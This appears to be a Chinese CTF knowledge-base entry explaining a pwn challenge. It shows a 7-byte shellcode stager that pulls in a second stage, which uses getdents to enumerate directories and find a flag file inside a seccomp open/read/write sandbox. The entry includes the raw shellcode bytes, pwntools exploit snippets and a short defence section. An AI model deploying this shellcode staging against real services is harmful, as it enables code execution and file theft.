---
id: ctf-pwn-shellcode-7byte-xchg-read-getdents-dir-bruteforce
title: 7 字节 shellcode 启动：xchg rdi,rsi + mov dl,0x80 + syscall 拉起 read 读入后续 orw 链；flag 目录未知时用 sys_getdents(78) 当 ls 递归爆破目录名
type: scenario
domain: ctf
path: ctf/pwn
technique: 7byte-shellcode-read-getdents-dir-bruteforce
tags:
- ctf
- pwn
- shellcode
- syscall
- getdents
- orw
- directory-bruteforce
- xchg
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:37:29+08:00'
  notes: 已对照原文与 exp 核对：7 字节 xchg rdi,rsi/mov dl,0x80/syscall 拉起 read、getdents(78) dump 目录项递归枚举 flag 路径与原文一致（rax/rdi/rsi 初值为按 exp 逆推的解释）；未复测。
url: /docs/ctf/pwn/ctf-pwn-shellcode-7byte-xchg-read-getdents-dir-bruteforce/
draft: false
kb_aliases:
- 7 字节 shellcode
- xchg rdi,rsi 拉起 read
- getdents 当 ls
- 未知 flag 目录爆破
- shellcoder 题解
---

## 一句话结论

一道只让输入 7 字节 shellcode 的 seccomp-orw 题：先用 `xchg rdi, rsi; mov dl, 0x80; syscall` 这 3+2+2 字节（依赖程序留下的 rax=read 号与 rdi/rsi 恰好为 buf/0）拉起一次 `read(0, buf, 0x80)` 把更长的第二阶段 shellcode 读进来；第二阶段用 `open(dirname)` + `sys_getdents`（rax=78）把目录项直接 dump 到 stdout 当 `ls` 用，按 `d_reclen` 解析出子目录名，对未知的 flag 目录做逐层目录枚举/爆破，最终在某一层看到 flag 文件路径再 `open+read+write` 读出。

## 原理

- **7 字节自举 read**：`\x48\x87\xf7` = `xchg rdi, rsi`，`\xb2\x80` = `mov dl, 0x80`，`\x0f\x05` = `syscall`。等价于把寄存器里的 buf 指针与 0 交换：`rdi=0(标准输入)`, `rsi=buf`（指向可写区域）, `rdx` 低字节置 0x80（原文环境 rdx 高字节为 0），`rax` 恰为 0（SYS_read）→ 执行 `read(0, buf, 0x80)`。输入的第二阶段 shellcode 覆盖到 buf 后，程序再次跳到 buf 执行。
- **只用 orw**：题目 seccomp 禁 execve，只能开文件/读/写；作者思路“只能 orw”。
- **未知 flag 目录 → getdents 当 ls**：不知道 flag 所在目录。第二阶段 shellcode 做：`open(dirname)` → `mov rax, 78`（SYS_getdents）/ `mov rdi, 3`（open 返回 fd）/ `mov rsi, rsp` / `mov rdx, 200` / `syscall` → `write(1, rsp, 200)`。
- **解析 linux_dirent**：每条记录布局 `d_ino(8) + d_off(8) + d_reclen(2) + d_name(可变)`；脚本以 18 为 `d_name` 起点偏移、读 `u16(line[d+16:d+18])` 作 `d_reclen` 前进（`d += clen`，直到 clen==0），扫描可打印字符串得到子目录名，过滤 `.`/`..`。
- **递归爆破**：从 `./flag` 起步，对每层目录各连一次远程并发 getdents，返回的子目录名拼成 `dirname+'/'+name` 加入下一层；当名字里出现 `flag` 即命中（`judge()` 里检查），也可以直接对目录名逐层猜（原文脚本用 `exp(dirname)` 递归，把每层结果写到 `dir0/dir1…`）。

## 触发条件

- 只能输入极少字节（7 字节）shellcode 且执行 rax/rdi/rsi/rdx 初值恰好可被 `xchg rdi,rsi; mov dl,imm; syscall` 利用为 read 的题目环境（原文为其 shellcoder 题）。
- seccomp 允许 open/read/write（getdents 也允许）；flag 路径未知但 flag 目录可被逐层枚举的远程环境。

## 利用步骤

1. 发第一段 7 字节：`\x48\x87\xf7\xb2\x80\x0f\x05`（xchg rdi,rsi; mov dl,0x80; syscall）。
2. 紧接着发第二阶段：`\x90`*7 填充 + `asm(shellcraft.open(dirname))` + `mov rax,78; mov rdi,3; mov rsi,rsp; mov rdx,200; syscall` + `mov rax,1; mov rdi,1; push rsp; pop rsi; mov rdx,200; syscall`。
3. 收输出并按 dirent 结构 parse：从 offset 18 起扫描字符串，`d_reclen=u16(line[d+16:d+18])` 步进直到 0；过滤 `.`/`..`。
4. 递归：把发现的子目录拼进列表，逐层再发第 2 步 payload；名字含 flag 即命中。
5. 命中后 `open(path); read; write` 输 flag（原文最终拿到 flag）。

## PoC

```python
# 第一段 7 字节 shellcode
shellcode  = '\x48\x87\xf7'   # xchg rdi, rsi
shellcode += '\xb2\x80'       # mov dl, 0x80
shellcode += '\x0f\x05'       # syscall  (read 读入后续)
p.send(shellcode)

# 第二阶段：orw + getdents 当 ls
open_code    = shellcraft.open(dirname)
getdents_code = 'mov rax,78;mov rdi,3;mov rsi,rsp;mov rdx,200;syscall'
write_code   = 'mov rax,1;mov rdi,1;push rsp;pop rsi;mov rdx,200;syscall'
shellcode2 = '\x90'*0x7 + asm(open_code) + asm(getdents_code) + asm(write_code)
p.send(shellcode2 + '\n')

# dirent 解析
d = 0
while d < 400:
    ...
    clen = u16(line[d+16:d+18]); d += clen
    if clen == 0: break
```

说明：PoC 按原文 exp 整理（远程地址已去）；原文在真实远端跑通并拿到 flag，本会话未复测。

## 变体与关联

- 关联：[[binary-pwn-rop-getdents64-directory-listing-unknown-flag-filename]]（未知 flag 文件名用 getdents64 列目录的 ROP 版）、[[binary-pwn-sandbox-escape-short-shellcode-mprotect-reread-rsp-shift]]（短 shellcode mprotect/getdents 类）、[[binary-pwn-stack-srop-mprotect-openat-shellcode-seccomp]]。
- 变体：若寄存器不满足 `xchg rdi,rsi`，可换 `push 0x3b;...` 之类 7 字节自举、或利用 rax 的其他 syscall 号；解析目录也可直接 `open(".")`/逐级 `openat`。

## 检测与防御

- 出题/防护：7 字节限制配合 seccomp 禁掉所有能重复读入的 syscall（含 read 第二次、mmap 等）或清空寄存器初值；flag 目录设置成不可枚举（权限/独立挂载）。
- 分析：连入后 dump 初始寄存器（rax/rdi/rsi/rdx）判断可用 syscall；命中 getdents 返回后按 dirent 长解析。
